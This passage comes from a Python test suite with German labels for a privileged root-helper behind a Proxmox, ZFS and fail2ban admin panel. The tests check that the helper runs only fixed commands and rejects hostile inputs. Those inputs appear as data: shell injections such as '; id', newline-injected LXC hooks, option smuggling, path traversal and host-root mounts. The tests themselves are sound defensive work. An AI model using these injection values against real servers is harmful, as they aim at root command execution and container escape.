    rejected('pvesh /nodes/x/execute', 'pvesh-create', '/nodes/pve1/execute', '--commands', 'id')
    rejected('pvesh /nodes/x/lxc (neuer CT)', 'pvesh-create', '/nodes/pve1/lxc', '--vmid', '999')
    rejected('pvesh get /access/ticket', 'pvesh-get', '/access/ticket')
    rejected('pvesh get /nodes/x/../access', 'pvesh-get', '/nodes/pve1/../../access/users')
    rejected('pvesh config hookscript', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--hookscript', 'local:snippets/x.sh')
    rejected('pvesh config mp0', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--mp0', '/,mp=/host')
    rejected('pvesh Option-Injektion im Wert', 'pvesh-create', '/cluster/firewall/rules', '--comment', '--action')
    rejected('pvesh Wert mit Leerzeichen-Option', 'pvesh-create', '/cluster/firewall/rules', '--dport', '22 --enable 0')
    rejected('pvesh VMID zu klein', 'pvesh-get', '/nodes/pve1/lxc/1/config')
    rejected('pvesh onboot 2', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--onboot', '2')
    rejected('pvesh doppelte Option', 'pvesh-set', '/nodes/pve1/lxc/100/config', '--cores', '1', '--cores', '2')
    # guest config clone
    src = ('arch: amd64\ncores: 2\nhostname: web\nmemory: 1024\n'
           'net0: name=eth0,bridge=vmbr1,gw=10.10.10.1,hwaddr=BC:24:11:00:00:01,ip=10.10.10.100/24,type=veth\n'
           'rootfs: local-zfs:subvol-100-disk-0,size=8G\n\n[snap1]\nhostname: web\n')
    R.write('/etc/pve/lxc/100.conf', src)
    rc, out, err = h('guest-conf-clone', 'lxc', '100', '105', 'web-test', '--ip', '10.10.10.105/24', '--dns', '1.1.1.1')
    new = R.read('/etc/pve/lxc/105.conf') if rc == 0 else ''
    ok(rc == 0 and 'hostname: web-test\n' in new and 'subvol-105-disk-0' in new and 'ip=10.10.10.105/24' in new
       and 'BC:24:11:00:00:01' not in new and '[snap1]' not in new and new.endswith('nameserver: 1.1.1.1'),
       'guest-conf-clone schreibt neue Config', new + err)
    rejected('guest-conf-clone VMID belegt', 'guest-conf-clone', 'lxc', '100', '105', 'x', expect='vergeben')
    rejected('guest-conf-clone Name mit Zeilenumbruch', 'guest-conf-clone', 'lxc', '100', '106', 'x\nlxc.hook.start: id')
    rejected('guest-conf-clone IP mit Komma-Option', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--ip', '10.0.0.1/24,mp0=/')
    rejected('guest-conf-clone Bridge ungültig', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--bridge', 'vmbr0,firewall=0')
    rejected('guest-conf-clone DNS ungültig', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--dns', '1.1.1.1 search evil')
    rejected('guest-conf-clone fremde Option', 'guest-conf-clone', 'lxc', '100', '106', 'x', '--hookscript', 'x')
    rejected('guest-conf-clone VMID mit ../', 'guest-conf-clone', 'lxc', '../100', '106', 'x')
    R.write('/etc/pve/lxc/200.conf', 'hostname: a\nlxc.hook.start: /tmp/x.sh\n')
    rejected('guest-conf-clone Quelle mit lxc.hook', 'guest-conf-clone', 'lxc', '200', '201', 'b', expect='hook')
    R.write('/etc/pve/qemu-server/300.conf', 'name: vm\nhookscript: local:snippets/x.pl\nscsi0: local-zfs:vm-300-disk-0\n')
    rejected('guest-conf-clone Quelle mit hookscript', 'guest-conf-clone', 'qemu', '300', '301', 'b')
    ok(not R.exists('/etc/pve/lxc/201.conf') and not R.exists('/etc/pve/qemu-server/301.conf'), 'guest-conf-clone: nichts geschrieben bei Ablehnung')
    # pct
    R.stub('pct_config', out='net0: name=eth1,bridge=vmbr1,ip=10.10.10.5/24,gw=10.10.10.1\n')
    rc, out, err = h('lxc-net-inspect', '100')
    calls = argv_of(R.calls())
    ok(rc == 0 and json.loads(out)['config'].startswith('net0:') and calls == [
        ['pct', 'config', '100'],
        ['pct', 'exec', '100', '--', 'ip', '-4', 'route', 'show', 'table', 'main'],
        ['pct', 'exec', '100', '--', 'ip', '-4', '-o', 'addr', 'show', 'scope', 'global'],
        ['pct', 'exec', '100', '--', 'sh', '-lc', 'test -f /etc/network/interfaces && echo yes || echo no']], 'lxc-net-inspect: nur feste Befehle', calls)
    R.clear_stubs()
    rc, out, err = h('lxc-route-fix', '100', '10.10.10.1', 'eth1', 'persist', '10.8.0.0/24')
    calls = R.calls()
    script = calls[0]['argv'][6] if calls else ''
    ok(rc == 0 and calls[0]['argv'][:6] == ['pct', 'exec', '100', '--', 'sh', '-lc']
       and 'ip route replace 10.8.0.0/24 via 10.10.10.1 dev eth1\n' in script
       and "post-up ip route replace 10.8.0.0/24 via 10.10.10.1 dev eth1" in script, 'lxc-route-fix baut Skript selbst', script + err)
    rejected('pct exec beliebiger Befehl', 'lxc-route-fix', '100', '10.10.10.1', 'eth1', 'persist', '10.8.0.0/24; id')
    rejected('pct exec Interface-Injektion', 'lxc-route-fix', '100', '10.10.10.1', "eth1'; id; '", 'runtime', '10.8.0.0/24')
    rejected('pct exec Gateway kein IPv4', 'lxc-route-fix', '100', 'x', 'eth1', 'runtime', '10.8.0.0/24')
    rejected('pct VMID mit Option', 'lxc-net-inspect', '--help')


def t_zfs():
    print('ZFS')
    R.calls()
    h('zfs-snapshot', 'rpool/data/subvol-100-disk-0', 'manual-2026-12-04_120000')
    h('zfs-destroy-snapshot', 'rpool/data@zfs-auto-snap_daily-2026-12-01-0000')
    h('zfs-rollback', 'rpool/data@before update')
    h('zfs-clone', 'rpool/data/vm-100-disk-0@snap1', 'rpool/data/vm-105-disk-0')
    h('zfs-set-autosnap', 'rpool/data', 'off')
    h('zfs-list', 'snapshots')
    h('zfs-snapshots-of', 'rpool/data')
    h('zpool-list')
    calls = argv_of(R.calls())
    ok(calls == [
        ['zfs', 'snapshot', 'rpool/data/subvol-100-disk-0@manual-2026-12-04_120000'],
        ['zfs', 'destroy', 'rpool/data@zfs-auto-snap_daily-2026-12-01-0000'],
        ['zfs', 'rollback', '-r', 'rpool/data@before update'],
        ['zfs', 'clone', 'rpool/data/vm-100-disk-0@snap1', 'rpool/data/vm-105-disk-0'],
        ['zfs', 'set', 'com.sun:auto-snapshot=false', 'rpool/data'],
        ['zfs', 'list', '-t', 'snapshot', '-Hp', '-o', 'name,used,creation,refer', '-s', 'creation'],
        ['zfs', 'list', '-t', 'snapshot', '-o', 'name', '-H', '-r', 'rpool/data'],
        ['zpool', 'list', '-Hp', '-o', 'name,size,alloc,free,health,frag,cap']], 'zfs-Verben feste argv', calls)
    rejected('zfs destroy ohne @ (Dataset)', 'zfs-destroy-snapshot', 'rpool/data')
    rejected('zfs destroy -r', 'zfs-destroy-snapshot', '-r')
    rejected('zfs Name mit führendem -', 'zfs-rollback', '-Rf@x')
    rejected('zfs Dataset mit ..', 'zfs-clone', 'rpool/a@s', 'rpool/../x')
    rejected('zfs Dataset mit Leerzeichen', 'zfs-snapshot', 'rpool/a b', 'x')
    rejected('zfs set beliebige Property', 'zfs-set-autosnap', 'rpool/data', 'mountpoint=/etc')
    rejected('zfs list fremde Art', 'zfs-list', '-o')
    R.stub('zfs_get', out='-\n')
    R.calls()
    rc, _, err = h('zfs-destroy-clone', 'rpool/data')
    ok(rc == 2 and 'kein Klon' in err and argv_of(R.calls()) == [['zfs', 'get', '-H', '-o', 'value', 'origin', 'rpool/data']],
       'abgelehnt: zfs-destroy-clone auf Nicht-Klon (nur origin gelesen)', err)
    R.stub('zfs_get', out='rpool/data/vm-100-disk-0@snap1\n')
    R.calls()
    rc, _, _ = h('zfs-destroy-clone', 'rpool/data/vm-105-disk-0')
    ok(rc == 0 and argv_of(R.calls())[-1] == ['zfs', 'destroy', 'rpool/data/vm-105-disk-0'], 'zfs-destroy-clone auf Klon')
    R.clear_stubs()
    R.write('/etc/cron.hourly/zfs-auto-snapshot', '#!/bin/sh\nexec zfs-auto-snapshot --quiet --syslog --label=hourly --keep=24 //\n', 0o755)
    rc, _, err = h('zfs-retention', 'hourly', '48')
    ok(rc == 0 and '--keep=48 ' in R.read('/etc/cron.hourly/zfs-auto-snapshot') and mode_of('/etc/cron.hourly/zfs-auto-snapshot') == 0o755,
       'zfs-retention behält Modus 0755', err)
    rejected('zfs-retention 0', 'zfs-retention', 'hourly', '0')
    rejected('zfs-retention fremder Pfad', 'zfs-retention', '/etc/cron.d/x', '5')


def t_f2b():
    print('fail2ban')
    R.calls()
    h('f2b-status')
    h('f2b-status', 'sshd')
    h('f2b-unban', 'sshd', '2a01:4f8::1')
    h('f2b-restart')
    ok(argv_of(R.calls()) == [['fail2ban-client', 'status'], ['fail2ban-client', 'status', 'sshd'],
                              ['fail2ban-client', 'set', 'sshd', 'unbanip', '2a01:4f8::1'], ['systemctl', 'restart', 'fail2ban']],
       'f2b-status / unban / restart')
    rejected('f2b Jail mit Leerzeichen', 'f2b-unban', 'sshd banip', '1.2.3.4')
    rejected('f2b IP ungültig', 'f2b-unban', 'sshd', '1.2.3.4 --help')
    rejected('f2b Jail mit Option', 'f2b-status', '--dp')
    R.write('/var/log/fail2ban.log', ''.join('line %d\n' % i for i in range(200)))
    rc, out, _ = h('f2b-log')
    ok(rc == 0 and out.splitlines()[0] == 'line 120' and len(out.splitlines()) == 80, 'f2b-log letzte 80 Zeilen')


def t_unit(mod):
    print('Validierung (Modul)')
    # nginx tokenizer/validator equals PHP behaviour for generated configs
    ok(mod.validate_nginx_site('server {\n    listen 80;\n    location / {\n        proxy_set_header Host $host;\n        proxy_pass http://x;\n    }\n}\n') is None,
       'nginx: generierte Config gültig')
    ok(mod.validate_nginx_site('server { include snippets/fastcgi-php.conf; }') is None, 'nginx: snippets include gültig')
    ok(mod.validate_nginx_site('server { error_log "/var/log/nginx/x.log" warn; }') is None, 'nginx: quoted Log-Pfad gültig')
    ok(mod.validate_nginx_site("server { error_log '/etc/x'; }") is not None, 'nginx: quoted fremder Log-Pfad abgelehnt')
    ok(mod.wg_hook_value_ok('ip6tables -t nat -A POSTROUTING -o vmbr0 -j MASQUERADE; resolvconf -d tun.wg0 -m 0 -x'),
       'wg: erlaubte Hooks (Allowlist wie PHP)')
    ok(not mod.wg_hook_value_ok('iptables -A INPUT -j ACCEPT'), 'wg: INPUT-Regel nicht auf Allowlist')
    for path in ['/cluster/firewall/rules', '/nodes/pve-01/firewall/options', '/nodes/pve1/lxc/100/status/current',
                 '/nodes/pve1/qemu/999999999/config', '/nodes/pve1/storage', '/nodes/host.example.com/lxc']:
        try:
            mod.pvesh_match('get', path)
            good = True
        except mod.Reject:
            good = False
        ok(good, 'pvesh get erlaubt: ' + path)
    for bad in ['/nodes/pve1/lxc/100/../../../access', '/nodes//lxc', '/nodes/pve1/lxc/0100/config', '/version']:
        try:
            mod.pvesh_match('get', bad)
            good = False
        except mod.Reject:
            good = True
        ok(good, 'pvesh get abgelehnt: ' + bad)
    ok(mod.valid_cidr_list('10.0.0.0/24, fd00::/64') and not mod.valid_cidr_list('10.0.0.0/24,') , 'wg: CIDR-Liste')
    ok(not mod.valid_ip('fe80::1%eth0'), 'IP mit Zonen-ID abgelehnt')


def t_php_crosscheck(mod):
    """Every verb the PHP code calls must exist; every pvesh path pattern in PHP
    must match the helper's table for a sample node/VMID."""
    print('PHP-Abgleich')
    php = ''
    for d in ('api', '.'):
        for f in sorted(os.listdir(os.path.join(REPO, d))):
            if f.endswith('.php'):
                with open(os.path.join(REPO, d, f)) as fh:
                    php += fh.read()
    verbs = set(re.findall(r"(?:runRootHelper|rootHelperShellCommand|nginxSystemRun|aptRepoHelper)\('([a-z0-9-]+)'", php))
    verbs |= set(re.findall(r"nginxSystemWriteFile\([^;]*?'([a-z0-9-]+)', \[", php))
    missing = sorted(v for v in verbs if v not in mod.VERBS)
    ok(not missing and len(verbs) > 40, 'alle %d Verben aus PHP existieren im Helper' % len(verbs), missing)
    leftovers = re.findall(r'.*(?:[\'"]sudo -n |sudo [a-z/]|buildSudoCommand\(\[(?!LITE_UPDATER|PAM_HELPER|\$)).*', php)
    leftovers = [l.strip() for l in leftovers if not l.strip().startswith(('//', '*', '#'))
                 and 'function buildSudoCommand' not in l and 'login_hint' not in l and 'sudo fehlt' not in l]
    ok(not leftovers, 'keine direkten sudo-Aufrufe mehr in PHP', '\n'.join(leftovers))
    # pvesh paths used in PHP: substitute sample values and check them.
    paths = set(re.findall(r'pve(?:Get|Create|Set|Delete)\("([^"]+)"', php))
    paths |= set(re.findall(r"pve(?:Get|Create|Set|Delete)\('([^']+)'", php))
    paths |= set(re.findall(r"'pvesh-(?:get|create|set|delete)', (?:pveArgs\()?\[?\"([^\"]+)\"", php))
    methods = {'Get': 'get', 'Create': 'create', 'Set': 'set', 'Delete': 'delete'}
    calls = re.findall(r'pve(Get|Create|Set|Delete)\("((?:[^"\\]|\\.)+)"', php)
    calls += re.findall(r"pve(Get|Create|Set|Delete)\('([^']+)'", php)
    calls += [(m.capitalize(), p) for m, p in re.findall(r"'pvesh-(get|create|set|delete)', (?:pveArgs\()?\[?[\"']([^\"']+)[\"']", php)]
    bad = []
    for method, path in calls:
        sample = path
        if sample.endswith('/$endpoint'):  # vms.php: $endpoint = "<type>/<vmid>/config|clone"
            sample = sample[:-len('$endpoint')] + ('lxc/101/clone' if method == 'Create' else 'lxc/101/config')
        for var, val in (('{$g[\'vmid\']}', '101'), ('$basePath', '/nodes/pve1/lxc/101/firewall'), ('$node', 'pve1'),
                         ('$prefix', 'lxc'), ('$type', 'qemu'), ('$vmid', '101'), ('$pos', '3'), ('$snapName', 'clone-temp-1'),
                         ('$endpoint', 'lxc/101'), ('$startEndpoint', 'lxc/105/status/start'), ('$statusCmd', 'reboot'),
                         ('$path', '/cluster/firewall/rules/1')):
            sample = sample.replace(var, val)
        if sample.endswith('/rules/'):
            sample += '3'
        try:
            mod.pvesh_match(methods[method], sample)
        except mod.Reject:
            bad.append('%s %s -> %s' % (method, path, sample))
    ok(len(calls) > 30 and not bad, 'alle %d pvesh-Aufrufe aus PHP passen zur Pfad-Liste' % len(calls), '\n'.join(bad))


def main():
    global R
    R = Root()
    try:
        mod = load_module()
        t_general()
        t_cron()
        t_apt()
        t_nginx()
        t_certbot()
        t_sysconf()
        t_wireguard()
        t_pve()
        t_zfs()
        t_f2b()
        t_unit(mod)
        t_php_crosscheck(mod)
    finally:
        R.cleanup()
    print('\n%d ok, %d fehlgeschlagen' % (PASS, FAIL))
    return 1 if FAIL else 0


if __name__ == '__main__':
    sys.exit(main())
